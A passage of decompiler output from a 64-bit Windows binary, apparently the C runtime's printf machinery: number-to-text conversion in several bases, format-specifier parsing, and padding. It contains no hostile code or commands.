    uVar1 = 0x200;
    lVar2 = param_1 + 0x50;
  }
  else {
    uVar1 = *(ulonglong *)(param_1 + 0x450) >> 1;
  }
  pcVar3 = (char *)(lVar2 + -1 + uVar1);
  *(char **)(param_1 + 0x40) = pcVar3;
  pcVar4 = pcVar3;
  while ((0 < *(int *)(param_1 + 0x30) || (param_2 != 0))) {
    *(int *)(param_1 + 0x30) = *(int *)(param_1 + 0x30) + -1;
    cVar5 = (char)param_2 + (char)((ulonglong)param_2 / 10) * -10 + '0';
    param_2 = (uint)((ulonglong)param_2 / 10);
    if ('9' < cVar5) {
      cVar5 = (param_3 ^ 1) * ' ' + '\a' + cVar5;
    }
    *pcVar4 = cVar5;
    *(longlong *)(param_1 + 0x40) = *(longlong *)(param_1 + 0x40) + -1;
    pcVar4 = *(char **)(param_1 + 0x40);
  }
  *(int *)(param_1 + 0x48) = (int)pcVar3 - *(int *)(param_1 + 0x40);
  *(char **)(param_1 + 0x40) = pcVar4 + 1;
  return;
}


// Function: FUN_14000b774

void FUN_14000b774(longlong param_1,uint param_2,byte param_3)

{
  byte bVar1;
  ulonglong uVar2;
  byte *pbVar3;
  byte *pbVar4;
  longlong lVar5;
  
  lVar5 = *(longlong *)(param_1 + 0x458);
  if (lVar5 == 0) {
    uVar2 = 0x200;
    lVar5 = param_1 + 0x50;
  }
  else {
    uVar2 = *(ulonglong *)(param_1 + 0x450) >> 1;
  }
  pbVar3 = (byte *)(lVar5 + -1 + uVar2);
  *(byte **)(param_1 + 0x40) = pbVar3;
  pbVar4 = pbVar3;
  while ((0 < *(int *)(param_1 + 0x30) || (param_2 != 0))) {
    *(int *)(param_1 + 0x30) = *(int *)(param_1 + 0x30) + -1;
    bVar1 = (byte)param_2;
    param_2 = param_2 >> 4;
    bVar1 = (bVar1 & 0xf) + 0x30;
    if (0x39 < bVar1) {
      bVar1 = (param_3 ^ 1) * ' ' + '\a' + bVar1;
    }
    *pbVar4 = bVar1;
    *(longlong *)(param_1 + 0x40) = *(longlong *)(param_1 + 0x40) + -1;
    pbVar4 = *(byte **)(param_1 + 0x40);
  }
  *(int *)(param_1 + 0x48) = (int)pbVar3 - *(int *)(param_1 + 0x40);
  *(byte **)(param_1 + 0x40) = pbVar4 + 1;
  return;
}


// Function: FUN_14000b7f8

void FUN_14000b7f8(longlong param_1,ulonglong param_2)

{
  ulonglong uVar1;
  char *pcVar2;
  longlong lVar3;
  char *pcVar4;
  
  lVar3 = *(longlong *)(param_1 + 0x458);
  if (lVar3 == 0) {
    uVar1 = 0x200;
    lVar3 = param_1 + 0x50;
  }
  else {
    uVar1 = *(ulonglong *)(param_1 + 0x450) >> 1;
  }
  pcVar2 = (char *)(lVar3 + -1 + uVar1);
  *(char **)(param_1 + 0x40) = pcVar2;
  pcVar4 = pcVar2;
  for (; (0 < *(int *)(param_1 + 0x30) || (param_2 != 0)); param_2 = param_2 >> 3) {
    *(int *)(param_1 + 0x30) = *(int *)(param_1 + 0x30) + -1;
    *pcVar4 = ((byte)param_2 & 7) + 0x30;
    *(longlong *)(param_1 + 0x40) = *(longlong *)(param_1 + 0x40) + -1;
    pcVar4 = *(char **)(param_1 + 0x40);
  }
  *(int *)(param_1 + 0x48) = (int)pcVar2 - *(int *)(param_1 + 0x40);
  *(char **)(param_1 + 0x40) = pcVar4 + 1;
  return;
}


// Function: FUN_14000b868

void FUN_14000b868(longlong param_1,ulonglong param_2,byte param_3)

{
  ulonglong uVar1;
  longlong lVar2;
  char *pcVar3;
  char *pcVar4;
  char cVar5;
  
  lVar2 = *(longlong *)(param_1 + 0x458);
  if (lVar2 == 0) {
    uVar1 = 0x200;
    lVar2 = param_1 + 0x50;
  }
  else {
    uVar1 = *(ulonglong *)(param_1 + 0x450) >> 1;
  }
  pcVar3 = (char *)(lVar2 + -1 + uVar1);
  *(char **)(param_1 + 0x40) = pcVar3;
  pcVar4 = pcVar3;
  while ((0 < *(int *)(param_1 + 0x30) || (param_2 != 0))) {
    *(int *)(param_1 + 0x30) = *(int *)(param_1 + 0x30) + -1;
    cVar5 = (char)param_2 + (char)(param_2 / 10) * -10 + '0';
    if ('9' < cVar5) {
      cVar5 = (param_3 ^ 1) * ' ' + '\a' + cVar5;
    }
    *pcVar4 = cVar5;
    *(longlong *)(param_1 + 0x40) = *(longlong *)(param_1 + 0x40) + -1;
    pcVar4 = *(char **)(param_1 + 0x40);
    param_2 = param_2 / 10;
  }
  *(int *)(param_1 + 0x48) = (int)pcVar3 - *(int *)(param_1 + 0x40);
  *(char **)(param_1 + 0x40) = pcVar4 + 1;
  return;
}


// Function: FUN_14000b918

void FUN_14000b918(longlong param_1,ulonglong param_2,byte param_3)

{
  byte bVar1;
  ulonglong uVar2;
  byte *pbVar3;
  byte *pbVar4;
  longlong lVar5;
  
  lVar5 = *(longlong *)(param_1 + 0x458);
  if (lVar5 == 0) {
    uVar2 = 0x200;
    lVar5 = param_1 + 0x50;
  }
  else {
    uVar2 = *(ulonglong *)(param_1 + 0x450) >> 1;
  }
  pbVar3 = (byte *)(lVar5 + -1 + uVar2);
  *(byte **)(param_1 + 0x40) = pbVar3;
  pbVar4 = pbVar3;
  while ((0 < *(int *)(param_1 + 0x30) || (param_2 != 0))) {
    *(int *)(param_1 + 0x30) = *(int *)(param_1 + 0x30) + -1;
    bVar1 = (byte)param_2;
    param_2 = param_2 >> 4;
    bVar1 = (bVar1 & 0xf) + 0x30;
    if (0x39 < bVar1) {
      bVar1 = (param_3 ^ 1) * ' ' + '\a' + bVar1;
    }
    *pbVar4 = bVar1;
    *(longlong *)(param_1 + 0x40) = *(longlong *)(param_1 + 0x40) + -1;
    pbVar4 = *(byte **)(param_1 + 0x40);
  }
  *(int *)(param_1 + 0x48) = (int)pbVar3 - *(int *)(param_1 + 0x40);
  *(byte **)(param_1 + 0x40) = pbVar4 + 1;
  return;
}


// Function: FUN_14000b99c

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

undefined4 FUN_14000b99c(undefined8 *param_1)

{
  longlong *plVar1;
  FILE *pFVar2;
  undefined4 uVar3;
  undefined8 uVar4;
  undefined1 auStack_4b8 [32];
  ulonglong local_498;
  undefined8 local_490;
  undefined8 local_488;
  undefined8 local_480;
  undefined4 local_478;
  undefined1 local_474;
  undefined4 local_470;
  undefined4 local_46c;
  undefined4 local_468;
  undefined2 local_460;
  undefined4 local_450;
  undefined1 local_44c;
  undefined8 local_48;
  LPVOID pvStack_40;
  undefined8 local_38;
  undefined4 local_30;
  ulonglong local_28;
  
  local_28 = DAT_14004b040 ^ (ulonglong)auStack_4b8;
  plVar1 = (longlong *)param_1[1];
  pFVar2 = *(FILE **)*param_1;
  uVar4 = FUN_140012678(pFVar2);
  local_480 = *(undefined8 *)param_1[4];
  local_38 = *(undefined8 *)*param_1;
  local_488 = *(undefined8 *)param_1[3];
  local_498 = *(ulonglong *)param_1[2];
  local_490 = param_1[1];
  local_478 = 0;
  local_470 = 0;
  local_46c = 0;
  local_468 = 0;
  local_460 = 0;
  local_450 = 0;
  local_30 = 0;
  local_474 = 0;
  local_44c = 0;
  local_48 = 0;
  pvStack_40 = (LPVOID)0x0;
  uVar3 = FUN_14000bbb4(&local_498);
  FUN_14000f150(pvStack_40);
  pvStack_40 = (LPVOID)0x0;
  FUN_140012740((char)uVar4,pFVar2,plVar1);
  return uVar3;
}


// Function: FUN_14000bab8

void FUN_14000bab8(char *param_1,longlong *param_2)

{
  char cVar1;
  char *pcVar2;
  char *pcVar3;
  longlong lVar4;
  
  cVar1 = *param_1;
  while ((cVar1 != '\0' && (cVar1 != *(char *)**(undefined8 **)(*param_2 + 0xf8)))) {
    param_1 = param_1 + 1;
    cVar1 = *param_1;
  }
  if (cVar1 != '\0') {
    do {
      param_1 = param_1 + 1;
      pcVar2 = param_1;
      if (*param_1 == '\0') break;
    } while ((*param_1 + 0xbbU & 0xdf) != 0);
    do {
      pcVar3 = pcVar2;
      pcVar2 = pcVar3 + -1;
    } while (*pcVar2 == '0');
    pcVar3 = pcVar3 + -2;
    if (*pcVar2 != *(char *)**(undefined8 **)(*param_2 + 0xf8)) {
      pcVar3 = pcVar2;
    }
    lVar4 = (longlong)param_1 - (longlong)pcVar3;
    do {
      cVar1 = pcVar3[lVar4];
      pcVar3 = pcVar3 + 1;
      *pcVar3 = cVar1;
    } while (cVar1 != '\0');
  }
  return;
}


// Function: FUN_14000bb24

undefined1 FUN_14000bb24(longlong param_1,uint *param_2)

{
  longlong *plVar1;
  undefined8 uVar2;
  uint uVar3;
  undefined1 uVar4;
  ulonglong local_res8;
  ulonglong local_18;
  ulonglong *local_10;
  
  plVar1 = *(longlong **)(param_1 + 8);
  local_10 = &local_res8;
  local_res8 = *(longlong *)(param_1 + 0x10) - 1;
  uVar2 = *(undefined8 *)((longlong)plVar1 + 0x2c);
  local_18 = local_res8;
  uVar3 = FUN_14000ad98(plVar1,(longlong *)&local_18,10,1);
  *param_2 = uVar3;
  if (((*(char *)(*(longlong *)(param_1 + 8) + 0x30) == '\0') ||
      (uVar4 = 0, *(int *)(*(longlong *)(param_1 + 8) + 0x2c) != 0x22)) &&
     (uVar4 = 0, *(ulonglong *)(param_1 + 0x10) <= local_res8)) {
    *(ulonglong *)(param_1 + 0x10) = local_res8;
    uVar4 = 1;
  }
  *(undefined8 *)((longlong)plVar1 + 0x2c) = uVar2;
  return uVar4;
}


// Function: FUN_14000bbb4

undefined4 FUN_14000bbb4(ulonglong *param_1)

{
  int *piVar1;
  bool bVar2;
  char cVar3;
  int iVar4;
  undefined8 uVar5;
  ulonglong uVar6;
  byte bVar7;
  char *pcVar8;
  ulonglong *puVar9;
  longlong *plVar10;
  
  plVar10 = (longlong *)param_1[1];
  if ((_iobuf *)param_1[0x8c] == (_iobuf *)0x0) {
    *(undefined1 *)(plVar10 + 6) = 1;
    *(undefined4 *)((longlong)plVar10 + 0x2c) = 0x16;
  }
  else {
    bVar2 = __acrt_stdio_char_traits<char>::validate_stream_is_ansi_if_required
                      ((_iobuf *)param_1[0x8c]);
    if (!bVar2) {
      return 0xffffffff;
    }
    pcVar8 = (char *)param_1[2];
    if (pcVar8 != (char *)0x0) {
      iVar4 = (int)param_1[0x8d] + 1;
      *(int *)(param_1 + 0x8d) = iVar4;
      do {
        if (iVar4 == 2) {
          return (int)param_1[4];
        }
        *(undefined4 *)(param_1 + 9) = 0;
        *(undefined1 *)((longlong)param_1 + 0x24) = 0;
        cVar3 = *pcVar8;
        while( true ) {
          pcVar8 = pcVar8 + 1;
          param_1[2] = (ulonglong)pcVar8;
          *(char *)((longlong)param_1 + 0x39) = cVar3;
          if ((cVar3 == '\0') || ((int)param_1[4] < 0)) break;
          bVar7 = 0;
          if ((byte)(cVar3 - 0x20U) < 0x5b) {
            bVar7 = (&DAT_140020581)[(ulonglong)((int)cVar3 - 0x20U & 0x7f) * 2];
          }
          bVar7 = (&DAT_140020580)
                  [(ulonglong)((uint)*(byte *)((longlong)param_1 + 0x24) + (uint)bVar7 * 8 & 0x7f) *
                   2];
          *(byte *)((longlong)param_1 + 0x24) = bVar7;
          if (7 < bVar7) {
LAB_14000bf04:
            uVar6 = param_1[1];
            *(undefined1 *)(uVar6 + 0x30) = 1;
            *(undefined4 *)(uVar6 + 0x2c) = 0x16;
            plVar10 = (longlong *)param_1[1];
            goto LAB_14000bf1c;
          }
          if (bVar7 == 0) {
            plVar10 = (longlong *)param_1[1];
            *(undefined1 *)((longlong)param_1 + 0x4c) = 0;
            if ((char)plVar10[5] == '\0') {
              FUN_14000cb00(plVar10);
            }
            bVar7 = *(byte *)((longlong)param_1 + 0x39);
            if ((-2 < (char)bVar7) &&
               ((*(ushort *)(*(longlong *)plVar10[3] + (longlong)(char)bVar7 * 2) & 0x8000) != 0)) {
              if ((((*(uint *)(param_1[0x8c] + 0x14) >> 0xc & 1) == 0) ||
                  (*(longlong *)(param_1[0x8c] + 8) != 0)) &&
                 (uVar6 = FUN_14000d194(bVar7,(FILE *)param_1[0x8c],param_1[1]), (int)uVar6 == -1))
              {
                *(undefined4 *)(param_1 + 4) = 0xffffffff;
              }
              else {
                *(int *)(param_1 + 4) = (int)param_1[4] + 1;
              }
              bVar7 = *(byte *)param_1[2];
              param_1[2] = (ulonglong)((byte *)param_1[2] + 1);
              *(byte *)((longlong)param_1 + 0x39) = bVar7;
              if (bVar7 == 0) {
                uVar6 = param_1[1];
                *(undefined1 *)(uVar6 + 0x30) = 1;
                *(undefined4 *)(uVar6 + 0x2c) = 0x16;
                FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,
                              (longlong *)param_1[1]);
                goto LAB_14000bf04;
              }
            }
            if ((((*(uint *)(param_1[0x8c] + 0x14) >> 0xc & 1) == 0) ||
                (*(longlong *)(param_1[0x8c] + 8) != 0)) &&
               (uVar6 = FUN_14000d194(bVar7,(FILE *)param_1[0x8c],param_1[1]), (int)uVar6 == -1)) {
              *(undefined4 *)(param_1 + 4) = 0xffffffff;
            }
            else {
              *(int *)(param_1 + 4) = (int)param_1[4] + 1;
            }
          }
          else if (bVar7 == 1) {
            param_1[5] = 0;
            *(undefined1 *)(param_1 + 7) = 0;
            *(undefined4 *)(param_1 + 6) = 0xffffffff;
            *(undefined4 *)((longlong)param_1 + 0x34) = 0;
            *(undefined1 *)((longlong)param_1 + 0x4c) = 0;
          }
          else if (bVar7 == 2) {
            if (cVar3 == ' ') {
              *(uint *)(param_1 + 5) = (uint)param_1[5] | 2;
            }
            else if (cVar3 == '#') {
              *(uint *)(param_1 + 5) = (uint)param_1[5] | 0x20;
            }
            else if (cVar3 == '+') {
              *(uint *)(param_1 + 5) = (uint)param_1[5] | 1;
            }
            else if (cVar3 == '-') {
              *(uint *)(param_1 + 5) = (uint)param_1[5] | 4;
            }
            else if (cVar3 == '0') {
              *(uint *)(param_1 + 5) = (uint)param_1[5] | 8;
            }
          }
          else {
            if (bVar7 == 3) {
              if (cVar3 == '*') {
                piVar1 = (int *)param_1[3];
                param_1[3] = (ulonglong)(piVar1 + 2);
                iVar4 = *piVar1;
                *(int *)((longlong)param_1 + 0x2c) = iVar4;
                if (iVar4 < 0) {
                  *(uint *)(param_1 + 5) = (uint)param_1[5] | 4;
                  *(int *)((longlong)param_1 + 0x2c) = -iVar4;
                }
LAB_14000bd45:
                cVar3 = '\x01';
              }
              else {
                puVar9 = (ulonglong *)((longlong)param_1 + 0x2c);
LAB_14000bcef:
                cVar3 = FUN_14000bb24((longlong)param_1,(uint *)puVar9);
              }
            }
            else {
              if (bVar7 == 4) {
                *(undefined4 *)(param_1 + 6) = 0;
                goto LAB_14000bea1;
              }
              if (bVar7 == 5) {
                if (cVar3 == '*') {
                  piVar1 = (int *)param_1[3];
                  param_1[3] = (ulonglong)(piVar1 + 2);
                  iVar4 = *piVar1;
                  *(int *)(param_1 + 6) = iVar4;
                  if (iVar4 < 0) {
                    *(undefined4 *)(param_1 + 6) = 0xffffffff;
                  }
                  goto LAB_14000bd45;
                }
                puVar9 = param_1 + 6;
                goto LAB_14000bcef;
              }
              if (bVar7 == 6) {
                uVar6 = FUN_14000bf38(param_1);
                cVar3 = (char)uVar6;
              }
              else {
                if (bVar7 != 7) {
                  return 0xffffffff;
                }
                uVar5 = FUN_14000c0c0(param_1);
                cVar3 = (char)uVar5;
              }
            }
            if (cVar3 == '\0') {
              return 0xffffffff;
            }
          }
LAB_14000bea1:
          pcVar8 = (char *)param_1[2];
          cVar3 = *pcVar8;
        }
        *(int *)(param_1 + 0x8d) = (int)param_1[0x8d] + 1;
        iVar4 = (int)param_1[0x8d];
      } while( true );
    }
    uVar6 = param_1[1];
    *(undefined1 *)(uVar6 + 0x30) = 1;
    *(undefined4 *)(uVar6 + 0x2c) = 0x16;
    plVar10 = (longlong *)param_1[1];
  }
LAB_14000bf1c:
  FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,plVar10);
  return 0xffffffff;
}


// Function: FUN_14000bf38

ulonglong FUN_14000bf38(ulonglong *param_1)

{
  char cVar1;
  char *pcVar2;
  byte bVar3;
  undefined8 in_RAX;
  undefined7 uVar6;
  ulonglong uVar4;
  char *pcVar5;
  
  cVar1 = *(char *)((longlong)param_1 + 0x39);
  uVar6 = (undefined7)((ulonglong)in_RAX >> 8);
  pcVar5 = (char *)CONCAT71(uVar6,cVar1);
  if (cVar1 == 'F') {
    if ((*param_1 & 8) == 0) {
      *(undefined1 *)((longlong)param_1 + 0x24) = 7;
      uVar4 = FUN_14000c0c0(param_1);
      return uVar4;
    }
  }
  else if (cVar1 == 'N') {
    if ((*param_1 & 8) == 0) {
      *(undefined1 *)((longlong)param_1 + 0x24) = 8;
LAB_14000bf6a:
      uVar4 = param_1[1];
      *(undefined1 *)(uVar4 + 0x30) = 1;
      *(undefined4 *)(uVar4 + 0x2c) = 0x16;
      uVar4 = FUN_14000ee40((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0,(longlong *)param_1[1])
      ;
      return uVar4 & 0xffffffffffffff00;
    }
  }
  else {
    if (*(int *)((longlong)param_1 + 0x34) != 0) goto LAB_14000bf6a;
    if (cVar1 == 'I') {
      pcVar2 = (char *)param_1[2];
      cVar1 = *pcVar2;
      pcVar5 = (char *)CONCAT71(uVar6,cVar1);
      if ((cVar1 == '3') && (pcVar2[1] == '2')) {
        pcVar5 = pcVar2 + 2;
        *(undefined4 *)((longlong)param_1 + 0x34) = 10;
        param_1[2] = (ulonglong)pcVar5;
      }
      else if (cVar1 == '6') {
        if (pcVar2[1] == '4') {
          pcVar5 = pcVar2 + 2;
          *(undefined4 *)((longlong)param_1 + 0x34) = 0xb;
          param_1[2] = (ulonglong)pcVar5;
        }
      }
      else {
        bVar3 = cVar1 + 0xa8;
        pcVar5 = (char *)CONCAT71(uVar6,bVar3);
        if ((bVar3 < 0x21) && ((0x120821001U >> ((ulonglong)bVar3 & 0x3f) & 1) != 0)) {
          *(undefined4 *)((longlong)param_1 + 0x34) = 9;
        }
      }
    }
    else if (cVar1 == 'L') {
      *(undefined4 *)((longlong)param_1 + 0x34) = 8;
    }
    else if (cVar1 == 'T') {
      *(undefined4 *)((longlong)param_1 + 0x34) = 0xd;
    }
    else {
      if (cVar1 == 'h') {
        if (*(char *)param_1[2] == 'h') {
          param_1[2] = (ulonglong)((char *)param_1[2] + 1);
          pcVar5 = (char *)0x1;
        }
        else {
          pcVar5 = (char *)0x2;
        }
      }
      else {
        if (cVar1 == 'j') {
          *(undefined4 *)((longlong)param_1 + 0x34) = 5;
          goto LAB_14000c0b8;
        }
        if (cVar1 != 'l') {
          if (cVar1 == 't') {
            *(undefined4 *)((longlong)param_1 + 0x34) = 7;
          }
          else if (cVar1 == 'w') {
            *(undefined4 *)((longlong)param_1 + 0x34) = 0xc;
          }
          else if (cVar1 == 'z') {
            *(undefined4 *)((longlong)param_1 + 0x34) = 6;
          }
          goto LAB_14000c0b8;
        }
        if (*(char *)param_1[2] == 'l') {
          param_1[2] = (ulonglong)((char *)param_1[2] + 1);
          pcVar5 = (char *)0x4;
        }
        else {
          pcVar5 = (char *)0x3;
        }
      }
      *(int *)((longlong)param_1 + 0x34) = (int)pcVar5;
    }
  }
LAB_14000c0b8:
  return CONCAT71((int7)((ulonglong)pcVar5 >> 8),1);
}


// Function: FUN_14000c0c0

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

ulonglong FUN_14000c0c0(ulonglong *param_1)

{
  ulonglong *puVar1;
  ulonglong *puVar2;
  char cVar3;
  ushort uVar4;
  longlong *plVar5;
  bool bVar6;
  int iVar7;
  ulonglong uVar8;
  ulonglong uVar9;
  longlong lVar10;
  undefined4 extraout_var;
  byte bVar11;
  undefined1 uVar12;
  uint uVar13;
  ulonglong uVar15;
  ushort *puVar16;
  int iVar17;
  undefined1 auStackY_88 [32];
  undefined8 local_50;
  undefined8 local_48;
  byte local_40 [8];
  ulonglong local_38;
  ulonglong uVar14;
  
  local_48 = 0xfffffffffffffffe;
  uVar8 = DAT_14004b040 ^ (ulonglong)auStackY_88;
  cVar3 = *(char *)((longlong)param_1 + 0x39);
  uVar12 = 0x78;
  local_38 = uVar8;
  if (cVar3 < 'e') {
    if (cVar3 == 'd') {
LAB_14000c1a3:
      *(uint *)(param_1 + 5) = (uint)param_1[5] | 0x10;
LAB_14000c1a7:
      uVar8 = FUN_14000b250((longlong)param_1,0);
    }
    else if (cVar3 < 'T') {
      if (cVar3 == 'S') {
LAB_14000c1e9:
        uVar8 = FUN_14000ca5c((longlong)param_1);
      }
      else {
        if (cVar3 != 'A') {
          if (cVar3 == 'C') {
LAB_14000c15d:
            uVar8 = FUN_14000c8d0((longlong)param_1);
            goto LAB_14000c20b;
          }
          if (((cVar3 != 'E') && (cVar3 != 'F')) && (cVar3 != 'G')) goto LAB_14000c212;
        }
LAB_14000c134:
        uVar8 = FUN_14000c674(param_1);
      }
    }
    else {
      if (cVar3 == 'X') goto LAB_14000c201;
      if (cVar3 != 'Z') {
        if (cVar3 != 'a') {
          if (cVar3 != 'c') goto LAB_14000c212;
          goto LAB_14000c15d;
        }
        goto LAB_14000c134;
      }
      uVar8 = FUN_14000c5f8((longlong)param_1);
    }
  }
  else if (cVar3 < 'p') {
    if (cVar3 == 'o') {
      if (((uint)param_1[5] >> 5 & 1) != 0) {
        *(uint *)(param_1 + 5) = (uint)param_1[5] | 0x80;
      }
      uVar8 = FUN_14000b04c((longlong)param_1);
    }
    else {
      if (((cVar3 == 'e') || (cVar3 == 'f')) || (cVar3 == 'g')) goto LAB_14000c134;
      if (cVar3 == 'i') goto LAB_14000c1a3;
      if (cVar3 != 'n') goto LAB_14000c212;
      uVar8 = FUN_14000c9a4((longlong)param_1);
    }
  }
  else {
    if (cVar3 == 'p') {
      *(undefined4 *)(param_1 + 6) = 0x10;
      *(undefined4 *)((longlong)param_1 + 0x34) = 0xb;
LAB_14000c201:
      bVar11 = 1;
    }
    else {
      if (cVar3 == 's') goto LAB_14000c1e9;
      if (cVar3 == 'u') goto LAB_14000c1a7;
      if (cVar3 != 'x') goto LAB_14000c212;
      bVar11 = 0;
    }
    uVar8 = FUN_14000b454((longlong)param_1,bVar11);
  }
LAB_14000c20b:
  uVar15 = 0;
  if ((char)uVar8 == '\0') {
LAB_14000c212:
    return uVar8 & 0xffffffffffffff00;
  }
  if ((char)param_1[7] != '\0') goto LAB_14000c5cc;
  local_50 = local_50 & 0xffffffffff000000;
  uVar13 = (uint)param_1[5];
  uVar8 = uVar15;
  if ((uVar13 >> 4 & 1) != 0) {
    if ((uVar13 >> 6 & 1) == 0) {
      if ((param_1[5] & 1) == 0) {
        if ((uVar13 >> 1 & 1) == 0) goto LAB_14000c267;
        local_50 = CONCAT71(local_50._1_7_,0x20);
      }
      else {
        local_50 = CONCAT71(local_50._1_7_,0x2b);
      }
    }
    else {
      local_50 = CONCAT71(local_50._1_7_,0x2d);
    }
    uVar8 = 1;
  }
LAB_14000c267:
  cVar3 = *(char *)((longlong)param_1 + 0x39);
  if (((cVar3 + 0xa8U & 0xdf) != 0) || (bVar6 = true, (uVar13 >> 5 & 1) == 0)) {
    bVar6 = false;
  }
  if ((bVar6) || ((cVar3 + 0xbfU & 0xdf) == 0)) {
    *(undefined1 *)((longlong)&local_50 + uVar8) = 0x30;
    if ((cVar3 == 'X') || (cVar3 == 'A')) {
      uVar12 = 0x58;
    }
    *(undefined1 *)((longlong)&local_50 + uVar8 + 1) = uVar12;
    uVar8 = uVar8 + 2;
  }
  iVar7 = (int)uVar8;
  iVar17 = (*(int *)((longlong)param_1 + 0x2c) - (int)param_1[9]) - iVar7;
  if (((uVar13 & 0xc) == 0) && (uVar8 = param_1[1], uVar14 = uVar15, 0 < iVar17)) {
    while ((((*(uint *)(param_1[0x8c] + 0x14) >> 0xc & 1) != 0 &&
            (*(longlong *)(param_1[0x8c] + 8) == 0)) ||
           (uVar9 = FUN_14000d194(0x20,(FILE *)param_1[0x8c],uVar8), (int)uVar9 != -1))) {
      uVar9 = param_1[4];
      *(int *)(param_1 + 4) = (int)uVar9 + 1;
      if (((int)uVar9 == -2) ||
         (uVar13 = (int)uVar14 + 1, uVar14 = (ulonglong)uVar13, iVar17 <= (int)uVar13))
      goto LAB_14000c31c;
    }
    *(undefined4 *)(param_1 + 4) = 0xffffffff;
  }
LAB_14000c31c:
  puVar2 = param_1 + 0x8c;
  puVar1 = param_1 + 4;
  if (((*(uint *)(*puVar2 + 0x14) >> 0xc & 1) == 0) || (*(longlong *)(*puVar2 + 8) != 0)) {
    FUN_14000cc14((longlong *)puVar2,(byte *)&local_50,iVar7,(int *)puVar1,param_1[1]);
  }
  else {
    *(int *)puVar1 = (int)*puVar1 + iVar7;
  }
  if (((((uint)param_1[5] >> 3 & 1) != 0) && (((uint)param_1[5] >> 2 & 1) == 0)) &&
     (uVar8 = param_1[1], uVar14 = uVar15, 0 < iVar17)) {
    while ((((*(uint *)(*puVar2 + 0x14) >> 0xc & 1) != 0 && (*(longlong *)(*puVar2 + 8) == 0)) ||
           (uVar9 = FUN_14000d194(0x30,(FILE *)*puVar2,uVar8), (int)uVar9 != -1))) {
      uVar9 = *puVar1;
      *(int *)puVar1 = (int)uVar9 + 1;
      if (((int)uVar9 == -2) ||
         (uVar13 = (int)uVar14 + 1, uVar14 = (ulonglong)uVar13, iVar17 <= (int)uVar13))
      goto LAB_14000c3c3;
    }
    *(int *)puVar1 = -1;
  }
LAB_14000c3c3:
  if ((*(char *)((longlong)param_1 + 0x4c) == '\0') || ((int)param_1[9] < 1)) {
    puVar2 = param_1 + 0x8c;
    puVar1 = param_1 + 4;
    if (((*(uint *)(*puVar2 + 0x14) >> 0xc & 1) == 0) ||
       (uVar8 = *puVar2, *(longlong *)(uVar8 + 8) != 0)) {
      uVar8 = FUN_14000cc14((longlong *)puVar2,(byte *)param_1[8],(int)param_1[9],(int *)puVar1,
                            param_1[1]);
    }
    else {
      *(int *)puVar1 = (int)*puVar1 + (int)param_1[9];
    }
  }
  else {
    plVar5 = (longlong *)param_1[1];
    if ((char)plVar5[5] == '\0') {
      FUN_14000cb00(plVar5);
    }
    puVar16 = (ushort *)param_1[8];
    uVar8 = plVar5[3];
    if (*(int *)(uVar8 + 0xc) == 0xfde9) {
      local_50 = 0;
      if ((int)param_1[9] != 0) {
        puVar1 = param_1 + 4;
        puVar2 = param_1 + 0x8c;
        uVar14 = uVar15;
        do {
          uVar4 = *puVar16;
          puVar16 = puVar16 + 1;
          lVar10 = FUN_140012370(local_40,(uint)uVar4,(int *)&local_50,param_1[1]);
          if (lVar10 == -1) {
            *(int *)puVar1 = -1;
            uVar8 = 0xffffffffffffffff;
            break;
          }
          if (((*(uint *)(*puVar2 + 0x14) >> 0xc & 1) == 0) ||
             (uVar8 = *puVar2, *(longlong *)(uVar8 + 8) != 0)) {
            uVar8 = FUN_14000cc14((longlong *)puVar2,local_40,(int)lVar10,(int *)puVar1,param_1[1]);
          }
          else {
            *(int *)puVar1 = (int)*puVar1 + (int)lVar10;
          }
          uVar13 = (int)uVar14 + 1;
          uVar14 = (ulonglong)uVar13;
        } while (uVar13 != (uint)param_1[9]);
      }
    }
    else if ((int)param_1[9] != 0) {
      puVar1 = param_1 + 0x8c;
      uVar14 = uVar15;
      do {
        local_50 = local_50 & 0xffffffff00000000;
        uVar4 = *puVar16;
        puVar16 = puVar16 + 1;
        iVar7 = FUN_140011e50((int *)&local_50,(undefined1 (*) [32])local_40,6,uVar4,
                              (longlong *)param_1[1]);
        uVar8 = CONCAT44(extraout_var,iVar7);
        if ((iVar7 != 0) || ((int)local_50 == 0)) {
          *(undefined4 *)(param_1 + 4) = 0xffffffff;
          break;
        }
        if (((*(uint *)(*puVar1 + 0x14) >> 0xc & 1) == 0) ||
           (uVar8 = *puVar1, *(longlong *)(uVar8 + 8) != 0)) {
          uVar8 = FUN_14000cc14((longlong *)puVar1,local_40,(int)local_50,(int *)(param_1 + 4),
                                param_1[1]);
        }
        else {
          *(int *)(param_1 + 4) = (int)param_1[4] + (int)local_50;
        }
        uVar13 = (int)uVar14 + 1;
        uVar14 = (ulonglong)uVar13;
      } while (uVar13 != (uint)param_1[9]);
    }
  }
  if (((-1 < (int)param_1[4]) &&
      (uVar13 = (uint)param_1[5] >> 2, uVar8 = (ulonglong)uVar13, (uVar13 & 1) != 0)) &&
     (uVar14 = param_1[1], 0 < iVar17)) {
    while ((((*(uint *)(param_1[0x8c] + 0x14) >> 0xc & 1) != 0 &&
            (*(longlong *)(param_1[0x8c] + 8) == 0)) ||
           (uVar8 = FUN_14000d194(0x20,(FILE *)param_1[0x8c],uVar14), (int)uVar8 != -1))) {
      uVar9 = param_1[4];
      uVar13 = (int)uVar9 + 1;
      uVar8 = (ulonglong)uVar13;
      *(uint *)(param_1 + 4) = uVar13;
      if (((int)uVar9 == -2) ||
         (uVar13 = (int)uVar15 + 1, uVar15 = (ulonglong)uVar13, iVar17 <= (int)uVar13))
      goto LAB_14000c5cc;
    }
    *(undefined4 *)(param_1 + 4) = 0xffffffff;
  }
LAB_14000c5cc:
  return CONCAT71((int7)(uVar8 >> 8),1);
}


// Function: FUN_14000c5f8

undefined8 FUN_14000c5f8(longlong param_1)

{
  ushort uVar1;
  int iVar2;
  undefined8 *puVar3;
  ushort *puVar4;
  ulonglong uVar5;
  bool bVar6;
  
  puVar3 = *(undefined8 **)(param_1 + 0x18);
  *(undefined8 **)(param_1 + 0x18) = puVar3 + 1;
  puVar4 = (ushort *)*puVar3;
  if ((puVar4 == (ushort *)0x0) || (*(longlong *)(puVar4 + 4) == 0)) {
    uVar5 = 6;
    *(char **)(param_1 + 0x40) = "(null)";
  }
  else {
    iVar2 = *(int *)(param_1 + 0x34);
